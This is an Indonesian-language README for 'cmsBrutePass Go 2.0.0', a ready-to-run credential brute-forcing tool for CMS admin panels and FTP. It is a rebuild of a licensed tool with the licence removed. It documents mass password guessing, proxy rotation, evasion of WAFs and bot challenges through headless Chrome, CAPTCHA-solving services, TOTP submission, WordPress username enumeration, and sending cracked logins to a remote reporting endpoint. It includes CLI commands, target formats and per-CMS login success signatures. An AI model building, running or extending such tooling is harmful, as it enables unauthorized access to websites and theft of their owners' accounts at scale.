# cmsBrutePass Go 2.0.0

Rebuild **CMSBrutePass 1.14** (aplikasi Delphi 32/64-bit yang bergantung pada lisensi
`auth.shwrk.ru:9999`) ke **Go**: satu executable mandiri, **tanpa lisensi**, **tanpa server auth**,
dengan tampilan dan alur kerja form asli (TMainForm) plus peningkatan kecepatan dan fitur modern.

- GUI: `cmsBrutePass.exe` (Windows, `-H=windowsgui`, manifest Common Controls 6 + DPI aware)
- CLI/headless/server: `cmsbrute-cli.exe`
- Versi: `cmsBrutePass Go 2.0.0` (`--version`)
- Modul: WordPress, Joomla, Drupal, MODX, Bitrix, OpenCart, Magento, DLE, ISPmanager, FTP

---

## 1. Mulai cepat

### GUI (seperti program asli)

```
dist\cmsBrutePass.exe
```

- Taruh `cmsBrutePass.exe` satu folder dengan `options.ini`, `hosts.txt`, `logins.txt`,
  `passwords.txt`, `proxy.txt`, `goods.txt`, `bads.txt` (semua sudah disertakan di `dist\`).
- Isi `hosts.txt`, pilih modul, klik **Run**. **Pause** menjeda, **Stop** menghentikan.
- `options.ini` dibaca otomatis saat start (kompatibel dengan file asli).

### CLI

```powershell
cd dist
.\cmsbrute-cli.exe --links hosts.txt --logins logins.txt --passwords passwords.txt ^
  --host-concurrency 8 --concurrency 200 --cms wordpress
```

Dry-run (tanpa menembak target):

```powershell
.\cmsbrute-cli.exe --dry-run
```

### Build dari source

Butuh Go 1.27+ (di mesin ini: `C:\Users\Fey\sdk\go\bin`). Cara tercepat:

```powershell
cd D:\Project\brute\gocmsbrute
powershell -ExecutionPolicy Bypass -File .\build.ps1
```

`build.ps1` menjalankan `go vet ./...`, `go test ./...`, lalu membangun kedua exe ke `dist\`.
Manual:

```powershell
$env:PATH = "C:\Users\Fey\sdk\go\bin;$env:PATH"
cd D:\Project\brute\gocmsbrute
go vet ./...
go test ./...
go build -ldflags "-H=windowsgui -s -w" -o dist\cmsBrutePass.exe ./cmd/cmsbrute
go build -ldflags "-s -w" -o dist\cmsbrute-cli.exe ./cmd/cmsbrute
```

`cmd\cmsbrute\rsrc.syso` (manifest `cmsbrute.manifest`: Common Controls 6.0 + dpiAware) sudah
ada satu folder dengan `main.go` dan otomatis ditautkan oleh `go build`. Jika diubah, regenerate:

```powershell
go install github.com/akavel/rsrc@latest
cd cmd\cmsbrute
rsrc -manifest cmsbrute.manifest -arch amd64 -o rsrc.syso
```

> Tanpa manifest Common Controls 6, walk gagal dengan `TTM_ADDTOOL failed`.

---

## 2. Struktur folder

```
D:\Project\brute\
├─ gocmsbrute\                    # PROGRAM UTAMA (Go)
│  ├─ README.md                   # dokumen ini (dokumentasi lengkap)
│  ├─ build.ps1                   # satu perintah: vet + test + build GUI & CLI ke dist\
│  ├─ go.mod / go.sum             # module cmsbrute
│  ├─ cmd\cmsbrute\               # source package main (semua kode Go di sini)
│  │  ├─ main.go                  # entry point: GUI bila tanpa argumen, CLI bila ada argumen
│  │  ├─ cli.go                   # flag CLI, progress, ringkasan, dry-run
│  │  ├─ gui.go                   # GUI walk (kontrol & caption form Delphi asli + strip Modern)
│  │  ├─ config.go                # Config, DefaultConfig, parser options.ini, validasi
│  │  ├─ models.go                # Kind/Outcome/Prepared/Input/Target/Stats
│  │  ├─ wordlist.go              # makro {sitename}/{domain}/{login}/UPPERALL/...; hosts.txt multi-opsi
│  │  ├─ httpclient.go            # net/http + cookie jar + proxy + parser form + evaluator math Jetpack
│  │  ├─ modules.go               # 9 modul CMS (Prepare/Attempt) + registry + hint auto-detect
│  │  ├─ ftp.go                   # modul FTP/FTPS (mini FTP client)
│  │  ├─ twofactor.go             # deteksi & submit form OTP 2FA
│  │  ├─ totp.go                  # HOTP/TOTP RFC 4226/6238 + parser otpauth://
│  │  ├─ captcha.go               # solver 2Captcha & Anti-Captcha
│  │  ├─ browser.go               # fallback browser via Chrome DevTools Protocol + websocket
│  │  ├─ browser_windows.go       # sembunyikan jendela Chrome (CREATE_NO_WINDOW)
│  │  ├─ browser_other.go         # stub non-Windows
│  │  ├─ proxy.go                 # ProxyPool (rotasi, backoff, health check)
│  │  ├─ store.go                 # goods/bads/log/wp/jsonl + resume state
│  │  ├─ reporting.go             # kirim good ke brute.php (legacy) & API JSON
│  │  ├─ engine.go                # scheduler host/sesi, retry, token refresh, block handling
│  │  ├─ cmsbrute_test.go         # 11 unit test (go test)
│  │  ├─ cmsbrute.manifest        # manifest Windows (Common Controls 6 + dpiAware)
│  │  └─ rsrc.syso                # manifest terkompilasi (ditautkan otomatis)
│  └─ dist\                       # PAKET SIAP JALAN (hasil build + config + README)
│     ├─ cmsBrutePass.exe         # GUI
│     ├─ cmsbrute-cli.exe         # CLI
│     ├─ options.ini / hosts.txt / logins.txt / passwords.txt / proxy.txt
│     └─ README.md                # panduan singkat paket
├─ legacy\original\               # binary & file asli CMSBrutePass 1.14 (referensi)
├─ modern\                        # arsip versi Python (referensi; report server & mock server)
└─ README.md                      # ringkasan root
```

Aturan singkat: **kode Go hanya di `cmd\cmsbrute\`**, **hasil siap pakai hanya di `dist\`**,
tidak ada file uji/scratch di dalam repo.

---

## 3. Fitur yang dipertahankan dari versi asli

| Fitur asli | Implementasi Go |
|---|---|
| File links/logins/passwords/goods/bads/proxys | `Config` + `Store`; semua bisa diubah dari GUI/CLI/`options.ini` |
| Proxy list + update + checker + tipe proxy | `proxy.go`: rotasi `ProxyPool`, backoff per proxy, unduh `ProxyLink`, health check HTTP, tipe http/https, Socks4, Socks5 |
| Thread count | `--threads` / `--host-concurrency` (sesi per host) + `--concurrency` (paralel global) |
| 9 CMS + FTP | `modules.go` & `ftp.go`: Joomla, Drupal, WordPress, MODX, OpenCart, Bitrix, FTP, ISP, DLE, Magento |
| WordPress author enumeration ("Get admin login") | `enumerateAuthors`: `/wp-json/wp/v2/users` + `/?author=N`, disimpan ke `WPLogins.txt` dan diprioritaskan sebagai login |
| 2 mode urutan brute | `--brute-method 0` = login-major (Link→Login→Pass), `1` = password-major (Login→Pass→Link), `2` = login-major (v2, saat ini setara 0); token refresh berjalan di semua mode |
| Makro wordlist | `{sitename}`, `{domain}`, `{domain1}`, `{tld}`, `{login}`, `{year}`, `{year2}`, `{month}`, `{day}`, `{UPPERALL}...{/UPPERALL}`, `{LOWERALL}...{/LOWERALL}`, `{UPPERONE}...{/UPPERONE}`, `{LOWERONE}...{/LOWERONE}` |
| `readFromLine` | `--read-from-line` (mulai dari baris N file password) |
| `badOnError` | `--bad-on-error` (error jaringan juga ditulis ke `bads.txt`) |
| `log` | `--log-file` (aktif/nonaktif via `--no-log` atau checkbox Log) |
| `options.ini` | Parser `[Main]` semua key asli: `LinksFilePath`, `LoginsFilePath`, `PasswordsFilePath`, `ProxysFilePath`, `GoodsFilePath`, `BadsFilePath`, `DBCheck`, `DBLink`, `DBKey`, `proxys`, `checkProxys`, `proxyLink`, `proxyUpdate`, `bruteMethod`, `threadCount`, `badOnError`, `joomla`, `drupal`, `wordpress`, `modx`, `opencart`, `bitrix`, `log`, `ftp`, `ISP`, `wordpressAuthor`, `proxyType`, `readFromLine`, `DLE`, `Magento` |
| Database script/key (brute.php) | `--db-check --db-link URL --db-key SECRET` mengirim `url`, `login`, `password`, `secret_key` (POST form) |

Kontrol GUI asli yang dipertahankan: `Links file`, `Read from line`, `Logins file`,
`Passwords file`, `Brute method` (3 radio), `Thread count`, `Goods file`, `Bads file`,
`Use proxys`, `Check proxys`, `Proxys count`, `Proxys file`, `Proxys list link`,
`Proxys update`, `Proxy autoupdate`, `Period (min.)`, `Proxy type` (http/https, Socks4, Socks5),
`Database`, `Script`, `Key`, `Modules` (10 checkbox + `Get admin login` + `Bad on siteError`),
status `Time passed`, `Time left`, `Goods`, `Bads`, `Links checked`, `Links queue`,
`Links count`, `Proxys count`, `Check count`, `Proxy check count`, `Admin logins`,
tombol `Run`, `Pause`, `Stop`, checkbox `Log`, `Test inet`, `ProgressBar1`, judul jendela
`cmsBrutePass`.

---

## 4. Peningkatan modern (Go)

1. **Kecepatan** — `net/http` + keep-alive pooling, goroutine per host dan per sesi,
   cookie jar per sesi, tanpa GIL. Hasil benchmark lokal (mock Node, 3000 percobaan WordPress):
   `conc=1 2.967 att/s`, `conc=8 5.915 att/s`, `conc=32 6.434 att/s`
   (pembanding Python aiohttp sebelumnya: `~1.353 att/s`).
2. **Auto-detect CMS cerdas** — hint URL (`wp-login`, `/administrator`, `/user/login`,
   `/manager`, `bitrix`, `opencart`, `magento`, `admin.php`, `ispmgr`) lalu fallback urutan modul;
   override per host dengan `cms=...` atau global `--cms`.
3. **Token refresh** — WordPress (`_wpnonce` + Jetpack math captcha otomatis), Joomla
   (`invalid token`/`JSession::checkToken`), Magento (`form_key`), dihitung di `token_refresh`.
4. **Rate limit / WAF handling** — HTTP 429/503 (`Retry-After`) dan 403 WAF/captcha memicu
   cooldown bertingkat (backoff), host ditandai blocked setelah `--block-threshold` (default 6)
   kegagalan beruntun; event `blocked` ditulis ke JSONL/log.
5. **Mode browser fallback (CDP)** — tanpa library berat: menjalankan Chrome/Edge/Chromium
   headless lalu mengemudikan halaman lewat WebSocket DevTools Protocol (`Page.navigate`,
   `Runtime.evaluate`). Dipicu otomatis saat HTML mengandung penanda JS challenge Cloudflare/
   DDoS-Guard/Sucuri/Imperva/PerimeterX (`--browser auto`), atau paksa dengan
   `--browser always`; `--browser-headed` menampilkan jendela; `CMSBRUTE_BROWSER` untuk path
   browser kustom. Browser mengisi form, submit, membaca CAPTCHA widget/gambar, menjawab OTP,
   dan menilai hasil.
6. **Solver CAPTCHA** — `--captcha-provider 2captcha|anticaptcha --captcha-api-key KEY`:
   reCAPTCHA v2, hCaptcha, Turnstile, dan gambar (`SolveImage`); base URL bisa dioverride
   `--captcha-api-url`.
7. **2FA / TOTP** — `--totp-secret` (base32 atau `otpauth://`), `--otp-code` statis, atau
   `--totp-file` (format `URL<TAB>SECRET`, `*` untuk global); per host via `totp=`/`otp=`.
   Kode bergeser ±1 step (RFC 4226/6238) dicoba otomatis saat form OTP terdeteksi. Jika 2FA
   diminta tetapi tidak ada kode, host dihentikan dengan event `error` yang jelas.
8. **Opsi per host** di `hosts.txt`: `cms=wordpress`, `cms=ftp`, `totp=SECRET`, `otp=123456`.
9. **Output terstruktur** — selain `goods.txt`/`bads.txt` tab-separated, tersedia `res.jsonl`
   (`event`: good/bad/error/blocked, field `url`, `login`, `password`, `cms`, `detail`, `time`).
10. **Reporting API modern** — `--report-url URL --report-token TOKEN` mengirim POST JSON
    `{url, login, password, cms, found_at}` dengan header `Authorization: Bearer TOKEN`.
11. **Resume** — `--resume --state state.json` melewati host yang sudah selesai.
12. **Rate limiter global** — `--rate N` membatasi percobaan/detik.
13. **TLS** — verifikasi aktif default; `--insecure` mematikan (browser ikut `--ignore-certificate-errors`).
14. **FTP TLS** — `--ftp-tls` untuk FTPS explicit (AUTH TLS).
15. **Monitoring** — progress bar CLI tiap 2 detik, ringkasan akhir (durasi, percobaan, kecepatan,
    good/bad/error/block, token refresh, host selesai/diblokir).
16. **Tanpa lisensi** — tidak ada koneksi ke `auth.shwrk.ru`, tidak ada `brute.key`, tidak ada
    pengecekan email/key.

---

## 5. Format file

### `hosts.txt`

```
URL [login1 login2 ...] [cms=...] [totp=...] [otp=...]
```

- URL tanpa skema otomatis diberi `http://`; FTP tulis `ftp://host[:port]`.
- Login inline menimpa file logins untuk host itu.
- Contoh:

```
http://site.test/wp-login.php
http://site2.test/ admin editor cms=wordpress
http://site3.test/administrator/index.php cms=joomla totp=JBSWY3DPEHPK3PXP
ftp://ftp.site.test cms=ftp
site4.test cms=modx otp=123456
```

### Wordlist

- Satu entri per baris; baris kosong dan komentar `#` diabaikan; BOM UTF-8 dibuang.
- Makro inline: `{sitename}`, `{domain}`, `{domain1}`, `{tld}`, `{login}`, `{year}`, `{year2}`,
  `{month}`, `{day}`.
- Makro blok: `{UPPERALL}...{/UPPERALL}`, `{LOWERALL}...{/LOWERALL}`,
  `{UPPERONE}...{/UPPERONE}`, `{LOWERONE}...{/LOWERONE}`.
- `{sitename}` = label pertama domain tanpa `www.`; `{login}` = login yang sedang dipakai.

### `proxy.txt`

Satu proxy per baris, format didukung:

```
1.2.3.4:8080
user:pass@1.2.3.4:8080
1.2.3.4:8080;user;pass
socks5://user:pass@1.2.3.4:1080
http://1.2.3.4:8080
```

Scheme default mengikuti pilihan tipe proxy (`--proxy-type`/radio GUI; `0`=http, `1`=socks4,
`2`=socks5). Catatan: library `x/net/proxy` hanya punya SOCKS5, jadi SOCKS4 diperlakukan
sebagai SOCKS5.

### Output

- `goods.txt`: `url<TAB>login<TAB>password<TAB>cms<TAB>YYYY-MM-DD HH:MM:SS`
- `bads.txt`: `url<TAB>login<TAB>password<TAB>cms<TAB>detail<TAB>timestamp`
- `log.log`: baris ber-timestamp; event `GOOD`, `ERROR`, `BLOCKED`, `WP-AUTHOR`
- `res.jsonl`: satu objek JSON per event
- `WPLogins.txt`: `url<TAB>author` hasil enumerasi WordPress
- `state.json`: daftar URL yang sudah selesai (untuk `--resume`)

---

## 6. Modul CMS

| Modul | Path default | Field login/pass | Sinyal sukses | Sinyal gagal |
|---|---|---|---|---|
| WordPress | `/wp-login.php` | `log` / `pwd` | satu `_wpnonce`, `wp-admin`, `wpadminbar` | `login_error`, `incorrect_password`, `reauth=1`, form masih ada |
| Joomla | `/administrator/index.php` | `username` / `passwd` | `.logout`, `task=logout`, redirect `/administrator/` tanpa form | `page-title">Error`, `form-login`, `username and password do not match` |
| Drupal | `/user/login` | `name` / `pass` | link logout, redirect non-login tanpa form | `unrecognized username or password`, form masih ada |
| MODX | `/manager/` | `username` / `password` | `modx.logout()`, redirect manager | `incorrect username or password`, form masih ada |
| Bitrix | `/bitrix/admin/index.php?login=yes` | `USER_LOGIN` / `USER_PASSWORD` | `setAuthResult(false)`, dashboard `adm-workarea` | pesan login/password salah + form |
| OpenCart | `/admin/index.php` | `login[username]` / `login[password]` | tidak ada field login di respons | `no match for username and/or password` |
| Magento | `/admin/` | `username` / `password` | halaman dashboard | `invalid login or password`, form ada; `invalid form key` → refresh token |
| DLE | `/admin.php` | `username` / `password` | halaman admin | `login-error`, `incorrect login or password` |
| ISPmanager | `/ispmgr` | deteksi otomatis field user + password | `logout`, redirect | pesan auth gagal |
| FTP | `ftp://host[:port]` | USER/PASS | 230 login ok | 530/430/431 |

Token refresh: WordPress (nonce diambil ulang + evaluasi math `jetpack_protect_answer`),
Joomla, Magento. Deteksi WAF/captcha HTML memakai penanda Cloudflare (`Just a moment`,
`cf-chl`, `challenges.cloudflare.com`), reCAPTCHA/hCaptcha/Turnstile, DataDome, PerimeterX,
Sucuri, Imperva, DDoS-Guard.

---

## 7. Referensi CLI

```
cmsbrute-cli.exe [opsi]
cmsbrute-cli.exe --help
cmsbrute-cli.exe --version
```

| Flag | Default | Keterangan |
|---|---|---|
| `--links FILE` | `hosts.txt` | daftar target |
| `--logins FILE` | `logins.txt` | wordlist login |
| `--passwords FILE` | `passwords.txt` | wordlist password |
| `--proxies FILE` | `proxy.txt` | daftar proxy |
| `--goods FILE` | `goods.txt` | hasil sukses |
| `--bads FILE` | `bads.txt` | hasil gagal |
| `--wp-logins FILE` | `WPLogins.txt` | hasil author WordPress |
| `--log-file FILE` | `log.log` | file log |
| `--jsonl FILE` | `res.jsonl` | output JSONL |
| `--state FILE` | `state.json` | file resume |
| `--cms NAME` | auto | paksa modul: wordpress, joomla, drupal, modx, bitrix, opencart, magento, dle, isp, ftp, browser |
| `--enable a,b,c` | semua | batasi modul aktif |
| `--concurrency N` | `100` | batas permintaan paralel global |
| `--host-concurrency N` / `--threads N` | `4` | sesi paralel per host |
| `--rate N` | `0` | batas percobaan/detik (0 = tanpa batas) |
| `--timeout S` | `5` | timeout koneksi (detik) |
| `--read-timeout S` | `12` | timeout baca (detik) |
| `--retries N` | `2` | retry error jaringan |
| `--max-per-host N` | `0` | batas percobaan per host (0 = semua) |
| `--brute-method N` | `0` | 0 login-major, 1 password-major, 2 login-major |
| `--ftp-tls` | off | FTPS explicit |
| `--wp-author` | off | aktifkan enumerasi author WordPress |
| `--wp-author-max N` | `10` | jumlah ID author yang diuji |
| `--proxy` | off | aktifkan rotasi proxy |
| `--proxy-check` | off | health-check proxy sebelum mulai |
| `--proxy-link URL` | link SOCKS5 TheSpeedX | sumber daftar proxy |
| `--proxy-update` | off | unduh ulang daftar proxy dari `--proxy-link` |
| `--proxy-checker URL` | `https://api.ipify.org` | URL health-check |
| `--no-stop-after-good` | off | lanjutkan walau sudah dapat kredensial |
| `--bad-on-error` | on* | tulis juga error jaringan ke `bads.txt` |
| `--read-from-line N` | `1` | mulai dari baris ke-N |
| `--no-bads` / `--no-log` | off | matikan file bads/log |
| `--resume` | off | lewati host yang ada di state file |
| `--db-check` | off | kirim ke `brute.php` |
| `--db-link URL` | – | URL `brute.php` |
| `--db-key KEY` | – | `secret_key` brute.php |
| `--report-url URL` | – | endpoint API JSON |
| `--report-token TOKEN` | – | Bearer token API |
| `--browser off\|auto\|always` | `auto` | mode fallback browser |
| `--browser-headed` | off | browser dengan jendela tampak |
| `--browser-timeout S` | `25` | timeout operasi browser |
| `--captcha-provider none\|2captcha\|anticaptcha` | none | solver captcha |
| `--captcha-api-key KEY` | – | API key solver |
| `--captcha-api-url URL` | layanan default | override base URL solver |
| `--totp-secret SECRET` | – | secret TOTP global (base32/otpauth) |
| `--otp-code CODE` | – | OTP statis global |
| `--totp-file FILE` | – | TOTP per host (`URL<TAB>SECRET`) |
| `--options FILE` | `options.ini` bila ada | file options.ini asli |
| `--no-options` | off | abaikan options.ini |
| `--dry-run` | off | tampilkan rencana tanpa request |
| `--quiet` | off | kurangi progress bar |
| `--insecure` | off | matikan verifikasi TLS |

\* Default `BadOnError=true` di config; `options.ini` dengan `badOnError=0` menimpanya.

---

## 8. Mode browser, CAPTCHA, dan 2FA

- Browser dicari berurutan: `CMSBRUTE_BROWSER` → Chrome/Edge di `Program Files` →
  cache Playwright (`%LOCALAPPDATA%\ms-playwright\chromium-*\chrome-win*\chrome.exe`) →
  `google-chrome`/`chromium`/`msedge` di PATH.
- Proses Chrome dijalankan dengan `--remote-debugging-port=<acak>`, profil sementara dihapus
  saat selesai, dan jendela disembunyikan (`CREATE_NO_WINDOW`) di Windows.
- Mode browser berjalan satu host dalam satu waktu (satu halaman per sesi). Host lain tetap
  memakai HTTP biasa.
- `--browser auto` hanya meluncurkan browser jika probe GET mendeteksi penanda JS challenge,
  atau jika baris host memakai `cms=browser`.
- Form OTP dideteksi dari input `otp`, `2fa`, `auth_code`, `verification`, `mfa`, `one-time-code`,
  `code`, `token` (tanpa input password di form yang sama). Kode yang dicoba: `otp` statis lalu
  TOTP `t-1`, `t`, `t+1` step.

Contoh 2FA:

```
http://site.test/wp-login.php admin totp=JBSWY3DPEHPK3PXP
```

```powershell
.\cmsbrute-cli.exe --links hosts.txt --logins logins.txt --passwords passwords.txt --totp-secret JBSWY3DPEHPK3PXP
```

---

## 9. Reporting server

`--report-url` mengirim JSON:

```http
POST /api/report HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"url":"http://site.test","login":"admin","password":"...","cms":"wordpress","found_at":"2026-12-26T14:00:00"}
```

Server penerima yang kompatibel tersedia di arsip Python `modern/server/report_server.py`
(SQLite + dashboard, endpoint `/api/report` dan `/health`). Mode legacy `brute.php` tetap
didukung lewat `--db-check --db-link --db-key`.

---

## 10. Verifikasi yang sudah dijalankan

Lingkungan: Windows 10 19045, i7-10870H (8C/16T), Go 1.27.5.

- `go test ./...` → **ok, 11 test lulus** (math evaluator, TOTP RFC vectors + otpauth,
  parsing proxy, parser login form ketat + checkbox, ekstraksi math Jetpack, opsi target +
  makro, urutan credential stream + readFromLine, deteksi form OTP, solver 2Captcha mock,
  solver Anti-Captcha mock, klasifikasi blok 429/403).
- Integrasi mock 9 CMS (`modern/tests/mock_server.py`): auto-detect + login → **9/9 good**
  (WordPress, Joomla, Drupal, MODX, Bitrix, OpenCart, Magento, DLE, ISP), 0 error.
- WordPress Jetpack math captcha: good. WordPress author enumeration: `WPLogins.txt` berisi
  `admin` & `editor`, dipakai lebih dulu.
- 2FA TOTP terhadap server mock OTP: dengan `totp=` → good; tanpa kode → event `error`
  `2FA required...` dan host berhenti.
- Rate limit 429 (`Retry-After: 0.3`, batas 25 req/s): backoff berjalan, event `blocked` tercatat,
  host selesai tanpa crash.
- Mode browser nyata (Chrome CDP headless) terhadap form WordPress mock: 3 percobaan →
  1 good (`browser dashboard`).
- GUI: jendela `cmsBrutePass` tampil, semua kontrol asli terlihat, klik Run dari GUI berjalan
  dan menulis `goods.txt`/`bads.txt`/`log.log`.
- Benchmark mock Node 3000 password WordPress: 2.967 att/s (conc 1), 5.915 att/s (conc 8),
  6.434 att/s (conc 32).

Belum diuji live: instance CMS internet nyata, solver 2Captcha/Anti-Captcha dengan API key asli,
server FTP/FTPS nyata, proxy SOCKS5 nyata, Cloudflare challenge nyata di mode browser,
lab Docker `modern/lab` (Docker tidak tersedia di mesin ini).

---

## 11. Catatan teknis & batasan

- Tidak ada kode lisensi, tidak ada pembacaan `brute.key`, tidak ada `\\.\PhysicalDrive0`,
  tidak ada koneksi ke `auth.shwrk.ru`.
- `go.mod` memakai module `cmsbrute`; dependency: `github.com/lxn/walk` + `github.com/lxn/win`
  (GUI), `github.com/gorilla/websocket` (CDP), `golang.org/x/net` (SOCKS5, HTTP/2).
- `regexp` Go tidak mendukung backreference; makro blok `{UPPERALL}...{/UPPERALL}` diproses
  manual oleh `applyBlockOnce`.
- `parseLoginForm` ketat: jika `required` field tidak ada di form mana pun, kembalikan `nil`
  (mencegah OpenCart salah menerima form Magento dan menandai password salah sebagai good).
- `FtpModule.Prepare` menolak URL `http://`/`https://`; modul FTP hanya dipertimbangkan untuk
  `ftp://` atau `cms=ftp`.
- Browser: satu sesi Chromium per engine; host mode browser diserialisasi dengan mutex.
  Mode ini lebih lambat (ratusan ms per percobaan) dan tidak ditujukan untuk brute volume besar.
- `Test inet` di GUI belum mengubah alur (placeholder perilaku asli).
